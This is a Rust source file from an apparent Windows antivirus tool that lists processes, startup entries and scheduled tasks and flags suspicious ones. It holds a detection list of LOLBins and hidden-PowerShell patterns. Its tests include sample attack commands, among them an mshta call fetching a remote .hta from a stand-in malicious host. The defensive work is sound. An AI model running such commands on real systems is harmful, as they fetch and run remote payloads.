use std::collections::{HashMap, HashSet};
use std::path::{Path, PathBuf};
use std::sync::{Mutex, OnceLock};

#[cfg(windows)]
use std::os::windows::process::CommandExt;

#[cfg(windows)]
const CREATE_NO_WINDOW: u32 = 0x0800_0000;

#[derive(Debug, Clone)]
pub struct ProcessEntry {
    pub pid: u32,
    pub name: String,
    pub path: String,
    pub memory_mb: f64,
    pub signed: Option<bool>,
}

#[derive(Debug, Clone)]
pub struct StartupEntry {
    pub id: String,
    pub source: String,
    pub name: String,
    pub command: String,
    pub exe_path: String,
    pub can_disable: bool,
}

#[derive(Debug, Clone)]
pub struct ScheduledTaskEntry {
    pub task_name: String,
    pub status: String,
    pub command: String,
    pub suspicious: bool,
    pub reason: Option<String>,
}

static AUTHENTICODE_CACHE: OnceLock<Mutex<HashMap<String, bool>>> = OnceLock::new();

fn cached_is_authenticode_signed(path: &str) -> Option<bool> {
    if path.is_empty() {
        return None;
    }
    let p = Path::new(path);
    if !p.exists() {
        return None;
    }
    let key = path.to_lowercase();
    let cache = AUTHENTICODE_CACHE.get_or_init(|| Mutex::new(HashMap::new()));
    if let Ok(guard) = cache.lock() {
        if let Some(&val) = guard.get(&key) {
            return Some(val);
        }
    }
    let signed = crate::scanner::is_authenticode_signed(p);
    if let Ok(mut guard) = cache.lock() {
        guard.insert(key, signed);
    }
    Some(signed)
}

#[cfg(windows)]
pub fn list_running_processes() -> Vec<ProcessEntry> {
    use windows_sys::Win32::Foundation::CloseHandle;
    use windows_sys::Win32::System::ProcessStatus::{
        EnumProcesses, GetProcessMemoryInfo, PROCESS_MEMORY_COUNTERS,
    };
    use windows_sys::Win32::System::Threading::{
        OpenProcess, QueryFullProcessImageNameW, PROCESS_NAME_WIN32,
        PROCESS_QUERY_LIMITED_INFORMATION,
    };

    let mut pids: Vec<u32> = vec![0; 2048];
    let mut bytes_returned: u32 = 0;

    loop {
        let cb = (pids.len() * std::mem::size_of::<u32>()) as u32;
        let ok = unsafe { EnumProcesses(pids.as_mut_ptr(), cb, &mut bytes_returned) };
        if ok == 0 {
            return Vec::new();
        }
        let count = (bytes_returned as usize) / std::mem::size_of::<u32>();
        if count < pids.len() {
            pids.truncate(count);
            break;
        }
        if pids.len() >= 32768 {
            pids.truncate(count);
            break;
        }
        pids.resize(pids.len() * 2, 0);
    }

    let mut entries = Vec::with_capacity(pids.len());

    for pid in pids {
        if pid == 0 {
            continue;
        }

        let handle = unsafe { OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, 0, pid) };
        if handle.is_null() {
            continue;
        }

        let mut buf: Vec<u16> = vec![0; 1024];
        let mut size: u32 = buf.len() as u32;
        let path = unsafe {
            let ok = QueryFullProcessImageNameW(handle, PROCESS_NAME_WIN32, buf.as_mut_ptr(), &mut size);
            if ok != 0 && size > 0 {
                String::from_utf16_lossy(&buf[..size as usize])
            } else {
                String::new()
            }
        };

        let mut pmc: PROCESS_MEMORY_COUNTERS = unsafe { std::mem::zeroed() };
        pmc.cb = std::mem::size_of::<PROCESS_MEMORY_COUNTERS>() as u32;
        let mem_ok = unsafe {
            GetProcessMemoryInfo(
                handle,
                &mut pmc as *mut PROCESS_MEMORY_COUNTERS,
                pmc.cb,
            )
        };
        let memory_mb = if mem_ok != 0 {
            (pmc.WorkingSetSize as f64) / (1024.0 * 1024.0)
        } else {
            0.0
        };

        unsafe {
            CloseHandle(handle);
        }

        if path.is_empty() {
            continue;
        }

        let name = Path::new(&path)
            .file_name()
            .and_then(|n| n.to_str())
            .map(|s| s.to_string())
            .unwrap_or_else(|| format!("PID {}", pid));

        let signed = cached_is_authenticode_signed(&path);

        entries.push(ProcessEntry {
            pid,
            name,
            path,
            memory_mb,
            signed,
        });
    }

    entries.sort_by(|a, b| {
        b.memory_mb
            .partial_cmp(&a.memory_mb)
            .unwrap_or(std::cmp::Ordering::Equal)
    });
    entries
}

#[cfg(not(windows))]
pub fn list_running_processes() -> Vec<ProcessEntry> {
    Vec::new()
}

#[cfg(windows)]
pub fn terminate_process(pid: u32) -> Result<(), String> {
    use windows_sys::Win32::Foundation::CloseHandle;
    use windows_sys::Win32::System::Threading::{OpenProcess, TerminateProcess, PROCESS_TERMINATE};

    if pid == 0 || pid == 4 {
        return Err("Kritik Windows sistem süreci (PID 0/4) sonlandırılamaz.".to_string());
    }
    if pid == std::process::id() {
        return Err("AegisAV kendi sürecini sonlandıramaz.".to_string());
    }

    let handle = unsafe { OpenProcess(PROCESS_TERMINATE, 0, pid) };
    if handle.is_null() {
        return Err(format!(
            "Süreç (PID {}) açılamadı. Yönetici yetkisi gerekebilir veya süreç zaten kapanmış olabilir.",
            pid
        ));
    }

    let ok = unsafe { TerminateProcess(handle, 1) };
    unsafe {
        CloseHandle(handle);
    }

    if ok != 0 {
        Ok(())
    } else {
        Err(format!(
            "Süreç (PID {}) sonlandırılamadı. Yönetici yetkisi gerekebilir.",
            pid
        ))
    }
}

#[cfg(not(windows))]
pub fn terminate_process(_pid: u32) -> Result<(), String> {
    Err("Süreç sonlandırma yalnızca Windows'ta desteklenir.".to_string())
}

fn expand_env_vars(input: &str) -> String {
    let mut out = input.to_string();
    let vars = [
        "LOCALAPPDATA",
        "APPDATA",
        "PROGRAMFILES",
        "PROGRAMFILES(X86)",
        "PROGRAMW6432",
        "WINDIR",
        "SYSTEMROOT",
        "USERPROFILE",
        "COMMONPROGRAMFILES",
    ];
    for var in vars {
        if let Ok(val) = std::env::var(var) {
            let token_upper = format!("%{}%", var);
            let lower_out = out.to_lowercase();
            let lower_tok = token_upper.to_lowercase();
            if let Some(idx) = lower_out.find(&lower_tok) {
                let end = idx + lower_tok.len();
                out.replace_range(idx..end, &val);
            }
        }
    }
    out
}

fn extract_exe_path(command: &str) -> String {
    let trimmed = command.trim();
    if trimmed.is_empty() {
        return String::new();
    }
    let raw = if let Some(rest) = trimmed.strip_prefix('"') {
        match rest.find('"') {
            Some(end) => &rest[..end],
            None => rest,
        }
    } else {
        let lower = trimmed.to_lowercase();
        if let Some(pos) = lower.find(".exe") {
            &trimmed[..pos + 4]
        } else if let Some(pos) = lower.find(".bat") {
            &trimmed[..pos + 4]
        } else if let Some(pos) = lower.find(".cmd") {
            &trimmed[..pos + 4]
        } else if let Some(pos) = lower.find(".vbs") {
            &trimmed[..pos + 4]
        } else if let Some(pos) = lower.find(".ps1") {
            &trimmed[..pos + 4]
        } else {
            trimmed.split_whitespace().next().unwrap_or(trimmed)
        }
    };
    expand_env_vars(raw.trim())
}

#[cfg(windows)]
fn query_registry_run_key(full_key: &str, id_prefix: &str, source_label: &str) -> Vec<StartupEntry> {
    let output = std::process::Command::new("reg.exe")
        .args(["query", full_key])
        .creation_flags(CREATE_NO_WINDOW)
        .output();

    let Ok(out) = output else {
        return Vec::new();
    };
    if !out.status.success() {
        return Vec::new();
    }

    let text = String::from_utf8_lossy(&out.stdout);
    let mut items = Vec::new();
    let reg_markers = [
        "    REG_SZ    ",
        "    REG_EXPAND_SZ    ",
        "    REG_MULTI_SZ    ",
        "    REG_DWORD    ",
    ];

    for line in text.lines() {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with("HKEY_") {
            continue;
        }

        let mut matched: Option<(String, String)> = None;
        for marker in &reg_markers {
            if let Some(idx) = trimmed.find(marker) {
                let name = trimmed[..idx].trim().to_string();
                let value = trimmed[idx + marker.len()..].trim().to_string();
                matched = Some((name, value));
                break;
            }
        }

        if let Some((name, command)) = matched {
            if name.is_empty() || name == "(Default)" || name == "(Varsayılan)" {
                continue;
            }
            let exe_path = extract_exe_path(&command);
            items.push(StartupEntry {
                id: format!("{}|{}", id_prefix, name),
                source: source_label.to_string(),
                name,
                command,
                exe_path,
                can_disable: true,
            });
        }
    }

    items
}

#[cfg(windows)]
fn list_startup_folder_items() -> Vec<StartupEntry> {
    let startup_dir: Option<PathBuf> = std::env::var("APPDATA")
        .ok()
        .map(|a| PathBuf::from(a).join(r"Microsoft\Windows\Start Menu\Programs\Startup"))
        .or_else(|| {
            dirs::config_dir()
                .map(|d| d.join(r"Microsoft\Windows\Start Menu\Programs\Startup"))
        });

    let Some(dir) = startup_dir else {
        return Vec::new();
    };
    let Ok(read_dir) = std::fs::read_dir(&dir) else {
        return Vec::new();
    };

    let mut items = Vec::new();
    for entry in read_dir.flatten() {
        let path = entry.path();
        if !path.is_file() {
            continue;
        }
        let name = path
            .file_name()
            .and_then(|n| n.to_str())
            .unwrap_or("")
            .to_string();
        if name.is_empty() || name.eq_ignore_ascii_case("desktop.ini") {
            continue;
        }
        let full_path = path.to_string_lossy().to_string();
        items.push(StartupEntry {
            id: format!("folder|{}", full_path),
            source: "Başlangıç Klasörü".to_string(),
            name,
            command: full_path.clone(),
            exe_path: full_path,
            can_disable: true,
        });
    }
    items
}

#[cfg(windows)]
pub fn list_startup_items() -> Vec<StartupEntry> {
    let mut items = Vec::new();
    items.extend(query_registry_run_key(
        r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
        "hkcu",
        r"HKCU\...\Run",
    ));
    items.extend(query_registry_run_key(
        r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run",
        "hklm",
        r"HKLM\...\Run",
    ));
    items.extend(list_startup_folder_items());
    items
}

#[cfg(not(windows))]
pub fn list_startup_items() -> Vec<StartupEntry> {
    Vec::new()
}

#[cfg(windows)]
pub fn disable_startup_item(entry: &StartupEntry) -> Result<(), String> {
    if !entry.can_disable {
        return Err("Bu başlangıç girdisi devre dışı bırakılamaz.".to_string());
    }

    if let Some(val_name) = entry.id.strip_prefix("hkcu|") {
        let out = std::process::Command::new("reg.exe")
            .args([
                "delete",
                r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
                "/v",
                val_name,
                "/f",
            ])
            .creation_flags(CREATE_NO_WINDOW)
            .output()
            .map_err(|e| format!("reg.exe çalıştırılamadı: {}", e))?;

        if out.status.success() {
            Ok(())
        } else {
            let err_txt = String::from_utf8_lossy(&out.stderr).trim().to_string();
            Err(format!("HKCU girdisi silinemedi: {}", err_txt))
        }
    } else if let Some(val_name) = entry.id.strip_prefix("hklm|") {
        let out = std::process::Command::new("reg.exe")
            .args([
                "delete",
                r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run",
                "/v",
                val_name,
                "/f",
            ])
            .creation_flags(CREATE_NO_WINDOW)
            .output()
            .map_err(|e| format!("reg.exe çalıştırılamadı: {}", e))?;

        if out.status.success() {
            Ok(())
        } else {
            let err_txt = String::from_utf8_lossy(&out.stderr).trim().to_string();
            let combined = format!(
                "{} {}",
                err_txt,
                String::from_utf8_lossy(&out.stdout).trim()
            )
            .to_lowercase();
            if combined.contains("access is denied")
                || combined.contains("erişim engellendi")
                || combined.contains("denied")
                || combined.contains("izin")
            {
                Err(
                    "HKLM başlangıç girdisini devre dışı bırakmak için Yönetici (Administrator) yetkisi gereklidir. Lütfen AegisAV'yi yönetici olarak çalıştırın."
                        .to_string(),
                )
            } else {
                Err(format!(
                    "HKLM girdisi silinemedi (Yönetici yetkisi gerekebilir): {}",
                    err_txt
                ))
            }
        }
    } else if let Some(path_str) = entry.id.strip_prefix("folder|") {
        let p = Path::new(path_str);
        if !p.exists() {
            return Err("Başlangıç klasöründeki dosya artık mevcut değil.".to_string());
        }
        std::fs::remove_file(p)
            .map_err(|e| format!("Başlangıç dosyası kaldırılamadı: {}", e))
    } else {
        Err("Bilinmeyen başlangıç girdisi türü.".to_string())
    }
}

#[cfg(not(windows))]
pub fn disable_startup_item(_entry: &StartupEntry) -> Result<(), String> {
    Err("Başlangıç denetimi yalnızca Windows'ta desteklenir.".to_string())
}

fn parse_csv_records(input: &str) -> Vec<Vec<String>> {
    let mut records: Vec<Vec<String>> = Vec::new();
    let mut row: Vec<String> = Vec::new();
    let mut field = String::new();
    let mut in_quotes = false;
    let mut chars = input.chars().peekable();

    while let Some(c) = chars.next() {
        if in_quotes {
            if c == '"' {
                if chars.peek() == Some(&'"') {
                    chars.next();
                    field.push('"');
                } else {
                    in_quotes = false;
                }
            } else {
                field.push(c);
            }
        } else {
            match c {
                '"' => {
                    in_quotes = true;
                }
                ',' => {
                    row.push(std::mem::take(&mut field));
                }
                '\r' => {
                    if chars.peek() == Some(&'\n') {
                        chars.next();
                    }
                    row.push(std::mem::take(&mut field));
                    if row.iter().any(|f| !f.trim().is_empty()) {
                        records.push(std::mem::take(&mut row));
                    } else {
                        row.clear();
                    }
                }
                '\n' => {
                    row.push(std::mem::take(&mut field));
                    if row.iter().any(|f| !f.trim().is_empty()) {
                        records.push(std::mem::take(&mut row));
                    } else {
                        row.clear();
                    }
                }
                _ => {
                    field.push(c);
                }
            }
        }
    }

    if !field.is_empty() || !row.is_empty() {
        row.push(field);
        if row.iter().any(|f| !f.trim().is_empty()) {
            records.push(row);
        }
    }

    records
}

fn evaluate_task_command(command: &str) -> (bool, Option<String>) {
    let lower = command.trim().to_lowercase();
    if lower.is_empty() || lower == "n/a" {
        return (false, None);
    }

    let mut reasons: Vec<&str> = Vec::new();

    if lower.contains("powershell") || lower.contains("pwsh") {
        if lower.contains("-enc")
            || (lower.contains("-windowstyle") && lower.contains("hidden"))
            || lower.contains("-w hidden")
            || lower.contains("bypass")
        {
            reasons.push("Gizli/şifreli PowerShell komutu");
        }
    }

    let lolbins = [
        ("mshta", "mshta (LOLBin)"),
        ("wscript", "wscript (Betik motoru)"),
        ("cscript", "cscript (Betik motoru)"),
        ("certutil", "certutil (LOLBin)"),
        ("bitsadmin", "bitsadmin (LOLBin)"),
        ("regsvr32", "regsvr32 (LOLBin)"),
        ("rundll32", "rundll32 (LOLBin)"),
    ];
    for (needle, label) in lolbins {
        if lower.contains(needle) {
            reasons.push(label);
        }
    }

    if lower.contains(r"\appdata\local\temp\")
        || lower.contains(r"\temp\")
        || lower.contains(r"\users\public\")
    {
        reasons.push("Temp/Public dizininden çalıştırma");
    }

    if reasons.is_empty() {
        (false, None)
    } else {
        (true, Some(reasons.join(", ")))
    }
}

#[cfg(windows)]
pub fn list_scheduled_tasks() -> Vec<ScheduledTaskEntry> {
    let output = std::process::Command::new("schtasks.exe")
        .args(["/query", "/fo", "CSV", "/v"])
        .creation_flags(CREATE_NO_WINDOW)
        .output();

    let Ok(out) = output else {
        return Vec::new();
    };
    if !out.status.success() && out.stdout.is_empty() {
        return Vec::new();
    }

    let text = String::from_utf8_lossy(&out.stdout);
    let records = parse_csv_records(&text);
    if records.is_empty() {
        return Vec::new();
    }

    let header = &records[0];
    let find_col = |candidates: &[&str], fallback: usize| -> usize {
        header
            .iter()
            .position(|h| {
                let norm = h.trim().trim_start_matches('\u{feff}').to_lowercase();
                candidates.iter().any(|c| norm == *c)
            })
            .unwrap_or(fallback)
    };

    let task_idx = find_col(&["taskname", "görev adı", "gorev adi"], 1);
    let status_idx = find_col(&["status", "durum"], 3);
    let cmd_idx = find_col(
        &["task to run", "çalıştırılacak görev", "calistirilacak gorev"],
        8,
    );
    let header_task_label = header
        .get(task_idx)
        .map(|s| s.trim().to_lowercase())
        .unwrap_or_default();

    let mut seen: HashSet<String> = HashSet::new();
    let mut entries: Vec<ScheduledTaskEntry> = Vec::new();

    for row in records.iter().skip(1) {
        let Some(raw_name) = row.get(task_idx) else {
            continue;
        };
        let task_name = raw_name.trim().to_string();
        if task_name.is_empty() {
            continue;
        }
        let name_lower = task_name.to_lowercase();
        if !header_task_label.is_empty() && name_lower == header_task_label {
            continue;
        }
        if !seen.insert(name_lower.clone()) {
            continue;
        }

        let status = row
            .get(status_idx)
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty())
            .unwrap_or_else(|| "Bilinmiyor".to_string());

        let command = row
            .get(cmd_idx)
            .map(|s| s.trim().to_string())
            .unwrap_or_default();

        let (suspicious, reason) = evaluate_task_command(&command);

        if name_lower.starts_with(r"\microsoft\windows\") && !suspicious {
            continue;
        }

        entries.push(ScheduledTaskEntry {
            task_name,
            status,
            command,
            suspicious,
            reason,
        });
    }

    entries.sort_by(|a, b| {
        b.suspicious
            .cmp(&a.suspicious)
            .then_with(|| a.task_name.to_lowercase().cmp(&b.task_name.to_lowercase()))
    });
    entries.truncate(100);
    entries
}

#[cfg(not(windows))]
pub fn list_scheduled_tasks() -> Vec<ScheduledTaskEntry> {
    Vec::new()
}

#[cfg(windows)]
pub fn disable_scheduled_task(task_name: &str) -> Result<(), String> {
    let trimmed = task_name.trim();
    if trimmed.is_empty() {
        return Err("Geçersiz görev adı.".to_string());
    }

    let out = std::process::Command::new("schtasks.exe")
        .args(["/change", "/tn", trimmed, "/disable"])
        .creation_flags(CREATE_NO_WINDOW)
        .output()
        .map_err(|e| format!("schtasks.exe çalıştırılamadı: {}", e))?;

    if out.status.success() {
        Ok(())
    } else {
        let stderr_txt = String::from_utf8_lossy(&out.stderr).trim().to_string();
        let stdout_txt = String::from_utf8_lossy(&out.stdout).trim().to_string();
        let combined = format!("{} {}", stderr_txt, stdout_txt).to_lowercase();
        if combined.contains("access is denied")
            || combined.contains("erişim engellendi")
            || combined.contains("denied")
            || combined.contains("izin")
            || combined.contains("privilege")
        {
            Err(
                "Zamanlanmış görevi devre dışı bırakmak için Yönetici (Administrator) yetkisi gereklidir. Lütfen AegisAV'yi yönetici olarak çalıştırın."
                    .to_string(),
            )
        } else {
            let detail = if !stderr_txt.is_empty() {
                stderr_txt
            } else {
                stdout_txt
            };
            Err(format!(
                "Zamanlanmış görev devre dışı bırakılamadı (Yönetici yetkisi gerekebilir): {}",
                detail
            ))
        }
    }
}

#[cfg(not(windows))]
pub fn disable_scheduled_task(_task_name: &str) -> Result<(), String> {
    Err("Zamanlanmış görev yönetimi yalnızca Windows'ta desteklenir.".to_string())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parse_csv_records_handles_quoted_commas_and_escaped_quotes() {
        let csv = "\"HostName\",\"TaskName\",\"Status\",\"Task To Run\"\r\n\
\"DESKTOP-01\",\"\\MyCompany\\Sync, Job\",\"Ready\",\"powershell.exe -Command \"\"Write-Host a, b\"\"\"\r\n\
\"DESKTOP-01\",\"\\SimpleTask\",\"Disabled\",\"C:\\Tools\\app.exe\"\n";

        let rows = parse_csv_records(csv);
        assert_eq!(rows.len(), 3);
        assert_eq!(rows[0], vec!["HostName", "TaskName", "Status", "Task To Run"]);
        assert_eq!(
            rows[1],
            vec![
                "DESKTOP-01",
                r"\MyCompany\Sync, Job",
                "Ready",
                r#"powershell.exe -Command "Write-Host a, b""#,
            ]
        );
        assert_eq!(
            rows[2],
            vec!["DESKTOP-01", r"\SimpleTask", "Disabled", r"C:\Tools\app.exe"]
        );
    }

    #[test]
    fn evaluate_task_command_detects_suspicious_and_allows_clean() {
        let (sus_ps, reason_ps) =
            evaluate_task_command("powershell.exe -WindowStyle Hidden -EncodedCommand SQBFAFgA");
        assert!(sus_ps);
        assert!(reason_ps.unwrap_or_default().contains("PowerShell"));

        let (sus_mshta, reason_mshta) =
            evaluate_task_command("mshta.exe http://malicious.example/stage.hta");
        assert!(sus_mshta);
        assert!(reason_mshta.unwrap_or_default().contains("mshta"));

        let (sus_temp, reason_temp) =
            evaluate_task_command(r"C:\Users\Alice\AppData\Local\Temp\dropper.exe");
        assert!(sus_temp);
        assert!(reason_temp.unwrap_or_default().contains("Temp"));

        let (sus_clean, reason_clean) =
            evaluate_task_command(r#""C:\Program Files\Vendor\updater.exe" --silent"#);
        assert!(!sus_clean);
        assert!(reason_clean.is_none());
    }
}
